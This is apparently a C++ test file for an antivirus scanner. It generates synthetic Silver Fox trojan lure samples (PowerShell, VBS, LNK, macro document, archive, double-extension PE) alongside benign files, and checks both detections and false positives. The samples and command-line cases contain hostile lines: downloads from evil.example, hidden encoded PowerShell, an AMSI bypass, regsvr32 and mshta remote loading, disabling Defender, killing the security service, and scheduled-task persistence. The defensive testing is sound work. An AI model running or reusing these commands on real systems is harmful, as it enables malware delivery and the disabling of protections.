// 银狐木马启发式检出测试：在临时目录生成合成样本（脚本/LNK/Office/压缩包/伪装 PE），
// 使用完整 ScanPipeline（YARA + 静态启发 + 行为启发）验证检出与良性样本误报。

#include "av_common.h"
#include "av_heuristic.h"
#include "av_scan.h"

#include <filesystem>
#include <fstream>
#include <iostream>
#include <string>
#include <vector>
#include <windows.h>

namespace {

int g_pass = 0;
int g_fail = 0;

void WriteBytes(const std::wstring& path, const std::vector<uint8_t>& data) {
    std::filesystem::create_directories(std::filesystem::path(path).parent_path());
    std::ofstream f(path, std::ios::binary | std::ios::trunc);
    f.write(reinterpret_cast<const char*>(data.data()), static_cast<std::streamsize>(data.size()));
}

void WriteText(const std::wstring& path, const std::string& text) {
    std::vector<uint8_t> d(text.begin(), text.end());
    WriteBytes(path, d);
}

std::vector<uint8_t> MakeFakeLnk(const std::wstring& text, uint32_t showCmd) {
    std::vector<uint8_t> b(0x4C, 0);
    b[0] = 0x4C;
    b[0x3C] = static_cast<uint8_t>(showCmd);
    const wchar_t* w = text.c_str();
    const uint8_t* p = reinterpret_cast<const uint8_t*>(w);
    b.insert(b.end(), p, p + (wcslen(w) + 1) * sizeof(wchar_t));
    return b;
}

void Report(const std::string& name, const std::string& expected, const av::ScanResult& r) {
    bool ok = false;
    if (expected == "non-clean") ok = (r.verdict == "malicious" || r.verdict == "suspicious");
    else ok = (r.verdict == expected);
    if (ok) ++g_pass; else ++g_fail;
    std::cout << (ok ? "[PASS] " : "[FAIL] ") << name << " expect=" << expected
              << " got=" << r.verdict << " score=" << r.heuristicScore
              << " threat=" << r.threat << " msg=" << r.message;
    for (const auto& s : r.heuristicSignals) std::cout << " " << s.id << "(" << s.weight << ")";
    std::cout << std::endl;
}

void ReportBehavior(const std::string& name, const std::string& expected, const av::HeuristicResult& r) {
    bool ok = (r.verdict == expected);
    if (ok) ++g_pass; else ++g_fail;
    std::cout << (ok ? "[PASS] " : "[FAIL] ") << name << " expect=" << expected
              << " got=" << r.verdict << " score=" << r.score;
    for (const auto& s : r.signals) std::cout << " " << s.id << "(" << s.weight << ")";
    std::cout << std::endl;
}

} // namespace

int wmain(int argc, wchar_t** argv) {
    std::wstring base;
    wchar_t tempRoot[MAX_PATH] = {};
    if (argv[1]) {
        base = argv[1];
    } else if (::GetEnvironmentVariableW(L"TEMP", tempRoot, MAX_PATH) > 0) {
        base = std::wstring(tempRoot) + L"\\StarlingsHeuristicEval";
    } else {
        base = av::ExeDir() + L"heuristic_work";
    }
    std::wstring rulesDir = (argc > 2) ? argv[2] : (av::ExeDir() + L"rules");
    std::error_code ec;
    std::filesystem::create_directories(base, ec);
    av::Log::Init(base + L"\\Logs");

    av::EventBus bus;
    av::YaraEngine yara;
    bool rulesLoaded = yara.LoadDirectory(rulesDir);
    std::cout << "Rules loaded: " << yara.RuleCount() << " (" << (rulesLoaded ? "ok" : "failed") << ")" << std::endl;
    av::BehaviorModel ml;
    av::QuarantineManager q(base + L"\\Q");
    q.Init();
    av::JobSandbox sb;
    av::ScanPipeline pipeline(yara, ml, q, sb, bus);
    pipeline.SetSandboxEnabled(false);
    pipeline.SetAutoQuarantine(false);

    // ---------------- 恶意合成样本 ----------------
    std::wstring ps = base + L"\\税务稽查名单.ps1";
    WriteText(ps,
        "$ErrorActionPreference='SilentlyContinue'\n"
        "$c='SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA'\n"
        "$b=[Convert]::FromBase64String($c)\n"
        "$s=New-Object IO.MemoryStream(,$b)\n"
        "IEX (New-Object IO.StreamReader($s)).ReadToEnd()\n"
        "powershell -w hidden -enc SQBFAFgA\n"
        "(New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')\n"
        "$amsiInitFailed=$true\n");
    Report("malicious PowerShell stager (tax lure)", "malicious", pipeline.ScanFile(ps, false));

    std::wstring vbs = base + L"\\补贴名单.vbs";
    WriteText(vbs,
        "Set x = CreateObject(\"WScript.Shell\")\n"
        "x.Run \"powershell -w hidden -enc SQBFAFgA\", 0, False\n"
        "Set http = CreateObject(\"MSXML2.XMLHTTP\")\n"
        "http.Open \"GET\", \"http://evil.example/a.exe\", False\n"
        "http.Send\n"
        "Set s = CreateObject(\"ADODB.Stream\")\n");
    Report("malicious VBS dropper (subsidy lure)", "malicious", pipeline.ScanFile(vbs, false));

    std::wstring lnk = base + L"\\税务稽查名单.lnk";
    WriteBytes(lnk, MakeFakeLnk(L"powershell.exe -w hidden -enc SQBFAFgA http://evil.example/a.ps1", 7));
    Report("malicious LNK (hidden PowerShell)", "malicious", pipeline.ScanFile(lnk, false));

    std::wstring doc = base + L"\\企业所得税汇算清缴.docm";
    {
        std::string z = "PK\x03\x04 vbaProject.bin AutoOpen CreateObject WScript.Shell powershell URLDownloadToFile ADODB.Stream";
        WriteText(doc, z);
    }
    Report("malicious macro-enabled document", "malicious", pipeline.ScanFile(doc, false));

    std::wstring zip = base + L"\\发票补贴名单.zip";
    {
        // 以 NUL 分隔模拟 ZIP 中的文件名表项
        std::string z = "PK\x03\x04";
        z += "税务稽查名单.lnk";
        z.push_back('\0');
        z += "补贴名单.exe";
        z.push_back('\0');
        z += "readme.txt";
        WriteText(zip, z);
    }
    Report("malicious archive with LNK/EXE", "malicious", pipeline.ScanFile(zip, false));

    std::wstring fakePe = base + L"\\税务稽查名单.pdf.exe";
    std::wstring guardExe = av::ExeDir() + L"StarlingsEndpointSecurityGuard.exe";
    if (std::filesystem::exists(guardExe, ec)) {
        std::filesystem::copy_file(guardExe, fakePe, std::filesystem::copy_options::overwrite_existing, ec);
        std::ofstream append(fakePe, std::ios::binary | std::ios::app);
        append << "powershell.exe -encodedcommand SQBFAFgA; schtasks /create /tn up; "
                  "Set-Mppreference -DisableRealtimeMonitoring $true; currentversion\\run; "
                  "\xe8\xa1\xa5\xe8\xb4\xb4\xe5\x90\x8d\xe5\x8d\x95 \xe7\xa8\x8e\xe5\x8a\xa1\xef\xbc\x8c"
                  "URLDownloadToFile http://evil.example/a.exe";
        append.close();
        Report("malicious disguised PE (double extension + lure)", "malicious", pipeline.ScanFile(fakePe, false));
    } else {
        std::cout << "[SKIP] disguised PE test: guard exe not found at " << av::Utf8FromWide(guardExe) << std::endl;
    }

    // ---------------- 良性样本（应全部 clean） ----------------
    std::wstring goodPs1 = base + L"\\backup.ps1";
    WriteText(goodPs1, "Get-ChildItem C:\\Users\\Public | Sort-Object Length | Export-Csv C:\\Temp\\report.csv -NoTypeInformation\n");
    Report("benign PowerShell listing", "clean", pipeline.ScanFile(goodPs1, false));

    std::wstring goodPs2 = base + L"\\install.ps1";
    WriteText(goodPs2, "Set-ExecutionPolicy Bypass -Scope Process\nWrite-Host 'hello'\n");
    Report("benign PowerShell bypass scope", "clean", pipeline.ScanFile(goodPs2, false));

    std::wstring goodLnk = base + L"\\report-viewer.lnk";
    WriteBytes(goodLnk, MakeFakeLnk(L"C:\\Windows\\System32\\notepad.exe", 1));
    Report("benign LNK to notepad", "clean", pipeline.ScanFile(goodLnk, false));

    std::wstring goodZip = base + L"\\report.zip";
    WriteText(goodZip, "PK\x03\x04 readme.txt data.csv summary.pdf");
    Report("benign zip", "clean", pipeline.ScanFile(goodZip, false));

    std::wstring goodDoc = base + L"\\notes.docx";
    WriteText(goodDoc, "PK\x03\x04 word/document.xml [Content_Types].xml");
    Report("benign docx", "clean", pipeline.ScanFile(goodDoc, false));

    std::wstring goodExe = base + L"\\report-tool.exe";
    if (std::filesystem::exists(L"C:\\Windows\\System32\\notepad.exe", ec)) {
        std::filesystem::copy_file(L"C:\\Windows\\System32\\notepad.exe", goodExe, std::filesystem::copy_options::overwrite_existing, ec);
        Report("benign signed exe copied to temp", "clean", pipeline.ScanFile(goodExe, false));
    }

    // ---------------- 命令行行为启发 ----------------
    auto Beh = [&](const std::string& name, const std::string& expected, const std::string& img,
                   const std::string& cmd, const std::string& parent) {
        ReportBehavior(name, expected, av::HeuristicEngine::EvaluateCommandLine(img, cmd, parent));
    };
    Beh("behavior: Word spawns encoded PowerShell", "malicious",
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA", "C:\\Program Files\\Microsoft Office\\WINWORD.EXE");
    Beh("behavior: Office spawns lure exe in Public", "malicious",
        "C:\\Users\\Public\\税务稽查名单.exe", "\"C:\\Users\\Public\\税务稽查名单.exe\"", "C:\\Program Files\\WPS\\wps.exe");
    Beh("behavior: mshta remote HTA", "malicious",
        "C:\\Windows\\System32\\mshta.exe", "mshta.exe http://evil.example/pay.hta", "C:\\Windows\\explorer.exe");
    Beh("behavior: regsvr32 squiblydoo", "malicious",
        "C:\\Windows\\System32\\regsvr32.exe", "regsvr32.exe /s /n /u /i:http://evil.example/a.sct scrobj.dll", "C:\\Windows\\explorer.exe");
    Beh("behavior: wscript runs lure VBS in Public", "malicious",
        "C:\\Windows\\System32\\wscript.exe", "wscript.exe \"C:\\Users\\Public\\补贴名单.vbs\"", "C:\\Windows\\explorer.exe");
    Beh("behavior: cmd wrapper encoded PowerShell", "malicious",
        "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c powershell -w hidden -enc SQBFAFgA", "C:\\Windows\\explorer.exe");
    Beh("behavior: taskkill our service", "malicious",
        "C:\\Windows\\System32\\taskkill.exe", "taskkill.exe /f /im StarlingsEndpointSecuritySvc.exe", "C:\\Windows\\System32\\cmd.exe");
    Beh("behavior: schtasks persistence", "suspicious",
        "C:\\Windows\\System32\\schtasks.exe", "schtasks.exe /create /tn Update /tr \"C:\\Users\\Public\\x.exe\" /sc onlogon", "C:\\Windows\\System32\\cmd.exe");
    Beh("behavior: benign notepad open temp file", "clean",
        "C:\\Windows\\System32\\notepad.exe", "notepad.exe C:\\Temp\\notes.txt", "C:\\Windows\\explorer.exe");
    Beh("behavior: benign PowerShell list temp", "clean",
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -Command Get-ChildItem C:\\Temp", "C:\\Windows\\System32\\cmd.exe");
    Beh("behavior: benign cmd dir public", "clean",
        "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c dir C:\\Users\\Public", "C:\\Windows\\explorer.exe");
    Beh("behavior: benign chrome renderer", "clean",
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=renderer", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe");

    std::cout << "HEURISTIC_SUMMARY pass=" << g_pass << " fail=" << g_fail << std::endl;
    return g_fail == 0 ? 0 : 1;
}
